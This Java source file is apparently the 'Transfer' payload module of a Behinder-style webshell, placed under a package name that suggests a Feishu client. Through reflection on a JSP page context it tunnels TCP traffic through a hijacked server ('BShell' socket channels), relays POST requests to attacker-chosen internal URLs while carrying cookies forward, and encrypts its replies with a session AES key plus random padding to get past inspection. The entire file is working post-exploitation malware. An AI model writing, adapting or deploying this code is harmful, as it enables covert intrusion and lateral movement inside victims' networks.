package com.feishu.client.payload.java;

import com.unboundid.util.StaticUtils;
import java.io.ByteArrayOutputStream;
import java.io.DataInputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.lang.reflect.Method;
import java.net.HttpURLConnection;
import java.net.InetSocketAddress;
import java.net.URL;
import java.nio.channels.SocketChannel;
import java.util.Arrays;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.Map;
import java.util.Random;
import java.util.zip.GZIPInputStream;
import javafx.fxml.FXMLLoader;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import com.feishu.client.core.AppConstants;

public class Transfer {
    public static String target;
    public static String payloadBody;
    public static String type;
    public static String effectHeaders;
    public static String direction;
    private Object Request;
    private Object Response;
    private Object Session;

    /**
     * 作为入口方法接收上下文并触发结果写出。
     *
     * @param obj obj 参数
     * @return 处理后的结果数据
     */
    public boolean equals(Object obj) {
        Map<String, Object> result = new HashMap<>();
        try {
            fillContext(obj);
            if (type.equals("TCP")) {
                transSocket();
            } else if (type.equals("append")) {
                synchronized (this) {
                    Object payloadObj = sessionGetAttribute(this.Session, "transfer_" + target);
                    if (payloadObj == null) {
                        sessionSetAttribute(this.Session, "transfer_" + target, payloadBody);
                    } else {
                        sessionSetAttribute(this.Session, "transfer_" + target, payloadObj + payloadBody);
                    }
                }
                result.put("status", "success");
                try {
                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write = so.getClass().getMethod("write", byte[].class);
                    write.invoke(so, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                } catch (Exception e) {
                }
            } else {
                Map<String, String> headers = (Map) sessionGetAttribute(this.Session, target);
                if (headers == null) {
                    headers = new HashMap<>();
                    if (!effectHeaders.equals("")) {
                        for (String headerLine : effectHeaders.split(StaticUtils.EOL_LF)) {
                            String headerName = headerLine.split("\\|")[0];
                            String headerValue = headerLine.split("\\|")[1];
                            headers.put(headerName, headerValue);
                        }
                    }
                    sessionSetAttribute(this.Session, target, headers);
                }
                Map<String, Object> transResultObj = sendPostRequestBinary(target, headers, base64decode(payloadBody));
                Map<String, String> responseHeader = (Map) transResultObj.get("header");
                for (String headerName2 : responseHeader.keySet()) {
                    if (headerName2 != null) {
                        if (headerName2.equalsIgnoreCase("Set-Cookie")) {
                            headers.put("Cookie", responseHeader.get(headerName2));
                        }
                    }
                }
                if (responseHeader.get("status").equals("200")) {
                    Object so2 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write2 = so2.getClass().getMethod("write", byte[].class);
                    write2.invoke(so2, transResultObj.get("data"));
                    so2.getClass().getMethod("flush", new Class[0]).invoke(so2, new Object[0]);
                    so2.getClass().getMethod("close", new Class[0]).invoke(so2, new Object[0]);
                }
            }
            return true;
        } catch (Exception e2) {
            e2.printStackTrace();
            result.put("msg", e2.getMessage());
            result.put("status", "success");
            return true;
        }
    }

    /**
     * 处理 transSocket 业务逻辑。
     *
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void transSocket() throws Exception {
        String key = String.format("BShell_%s_%s", direction, target);
        byte[] payload = base64decode(payloadBody);
        SocketChannel bShellSocketChannel = (SocketChannel) sessionGetAttribute(this.Session, key);
        if (bShellSocketChannel == null || !bShellSocketChannel.isConnected() || !bShellSocketChannel.isOpen()) {
            if (direction.equals("Reverse")) {
                throw new Exception("No Reverse BShell for " + target);
            }
            bShellSocketChannel = SocketChannel.open();
            bShellSocketChannel.connect(new InetSocketAddress(target.split(":")[0], Integer.parseInt(target.split(":")[1])));
            sessionSetAttribute(this.Session, key, bShellSocketChannel);
        }
        try {
            bShellSocketChannel.socket().getOutputStream().write(payload);
            bShellSocketChannel.socket().getOutputStream().flush();
        } catch (Exception e) {
            bShellSocketChannel.close();
            bShellSocketChannel = null;
        }
        String result = new String(readLine(bShellSocketChannel.socket().getInputStream()));
        Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
        Method write = so.getClass().getMethod("write", byte[].class);
        write.invoke(so, result.getBytes());
        so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
        so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
    }

    /**
     * 读取 readLine 相关数据或状态。
     *
     * @param in in 参数
     * @return 处理后的结果数据
     * @throws IOException 调用过程中发生业务处理异常时抛出
     */
    private byte[] readLine(InputStream in) throws IOException {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        while (true) {
            int c = in.read();
            if (c == -1 || c == 10 || c == 13) {
                break;
            }
            bos.write(c);
        }
        return bos.toByteArray();
    }

    /**
     * 设置 setHeader 相关数据或状态。
     *
     * @param key key 参数
     * @param value value 参数
     */
    private void setHeader(String key, String value) {
        try {
            this.Response.getClass().getMethod("setHeader", String.class, String.class).invoke(this.Response, key, value);
        } catch (Exception e) {
        }
    }

    /**
     * 发送 sendPostRequestBinary 相关数据或状态。
     *
     * @param urlPath urlPath 参数
     * @param header header 参数
     * @param data data 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private Map<String, Object> sendPostRequestBinary(String urlPath, Map<String, String> header, byte[] data) throws Exception {
        Map<String, Object> result = new HashMap<>();
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        URL url = new URL(urlPath);
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
        conn.setConnectTimeout(15000);
        conn.setUseCaches(false);
        conn.setRequestMethod("POST");
        if (header != null) {
            Object[] keys = header.keySet().toArray();
            Arrays.sort(keys);
            for (Object key : keys) {
                conn.setRequestProperty(key.toString(), header.get(key));
            }
        }
        conn.setDoOutput(true);
        conn.setDoInput(true);
        conn.setUseCaches(false);
        OutputStream outwritestream = conn.getOutputStream();
        outwritestream.write(data);
        outwritestream.flush();
        outwritestream.close();
        if (conn.getResponseCode() == 200) {
            String encoding = conn.getContentEncoding();
            if (encoding != null) {
                if (encoding != null && encoding.equals("gzip")) {
                    GZIPInputStream gZIPInputStream = new GZIPInputStream(conn.getInputStream());
                    DataInputStream din = new DataInputStream(gZIPInputStream);
                    byte[] buffer = new byte[1024];
                    while (true) {
                        int length = din.read(buffer);
                        if (length == -1) {
                            break;
                        }
                        bos.write(buffer, 0, length);
                    }
                } else {
                    DataInputStream din2 = new DataInputStream(conn.getInputStream());
                    byte[] buffer2 = new byte[1024];
                    while (true) {
                        int length2 = din2.read(buffer2);
                        if (length2 == -1) {
                            break;
                        }
                        bos.write(buffer2, 0, length2);
                    }
                }
            } else {
                DataInputStream din3 = new DataInputStream(conn.getInputStream());
                byte[] buffer3 = new byte[1024];
                while (true) {
                    int length3 = din3.read(buffer3);
                    if (length3 == -1) {
                        break;
                    }
                    bos.write(buffer3, 0, length3);
                }
            }
            byte[] resData = bos.toByteArray();
            result.put("data", resData);
            Map<String, String> responseHeader = new HashMap<>();
            for (String key2 : conn.getHeaderFields().keySet()) {
                responseHeader.put(key2, conn.getHeaderField(key2));
            }
            responseHeader.put("status", conn.getResponseCode() + "");
            result.put("header", responseHeader);
            return result;
        }
        DataInputStream din4 = new DataInputStream(conn.getErrorStream());
        byte[] buffer4 = new byte[1024];
        while (true) {
            int length4 = din4.read(buffer4);
            if (length4 != -1) {
                bos.write(buffer4, 0, length4);
            } else {
                throw new Exception(new String(bos.toByteArray(), "GBK"));
            }
        }
    }

    /**
     * 加密 Encrypt 相关数据或状态。
     *
     * @param bs bs 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, AppConstants.AES_ALGORITHM);
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        bos.write(getMagic());
        return bos.toByteArray();
    }

    /**
     * 获取 getMagic 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; i++) {
            buf[i] = (byte) random.nextInt(256);
        }
        return buf;
    }

    /**
     * 填充 fillContext 相关数据或状态。
     *
     * @param obj obj 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map<String, Object> objMap = (Map) obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    /**
     * 处理 base64decode 业务逻辑。
     *
     * @param text text 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] base64decode(String text) throws Exception {
        String version = System.getProperty("java.version");
        byte[] result = null;
        try {
            if (version.compareTo("1.9") >= 0) {
                getClass();
                Class<?> cls = Class.forName("java.util.Base64");
                Object Decoder = cls.getMethod("getDecoder", null).invoke(cls, null);
                result = (byte[]) Decoder.getClass().getMethod("decode", String.class).invoke(Decoder, text);
            } else {
                getClass();
                Object Decoder2 = Class.forName("sun.misc.BASE64Decoder").newInstance();
                result = (byte[]) Decoder2.getClass().getMethod("decodeBuffer", String.class).invoke(Decoder2, text);
            }
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 处理 sessionGetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @return 处理后的结果数据
     */
    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception e) {
            e.printStackTrace();
        }
        return result;
    }

    /**
     * 处理 sessionSetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @param value value 参数
     */
    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    /**
     * 获取 getHeaderNames 相关数据或状态。
     *
     * @param request request 参数
     * @return 处理后的结果数据
     */
    private Enumeration<String> getHeaderNames(Object request) {
        Enumeration<String> result = null;
        try {
            result = (Enumeration) request.getClass().getMethod("getHeaderNames", new Class[0]).invoke(request, new Object[0]);
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 获取 getHeader 相关数据或状态。
     *
     * @param request request 参数
     * @param headerName headerName 参数
     * @return 处理后的结果数据
     */
    private String getHeader(Object request, String headerName) {
        String result = null;
        try {
            result = request.getClass().getMethod("getHeader", String.class).invoke(request, headerName).toString();
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 构建 buildJson 相关数据或状态。
     *
     * @param entity entity 参数
     * @param encode encode 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String buildJson(Map<String, Object> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.getOrDefault(key, FXMLLoader.NULL_KEYWORD).toString();
            if (encode) {
                if (version.compareTo("1.9") >= 0) {
                    getClass();
                    Class<?> cls = Class.forName("java.util.Base64");
                    Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
                    value = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, value.getBytes("UTF-8"));
                } else {
                    getClass();
                    Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
                    value = ((String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, value.getBytes("UTF-8"))).replace(StaticUtils.EOL_LF, "").replace("\r", "");
                }
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }
}
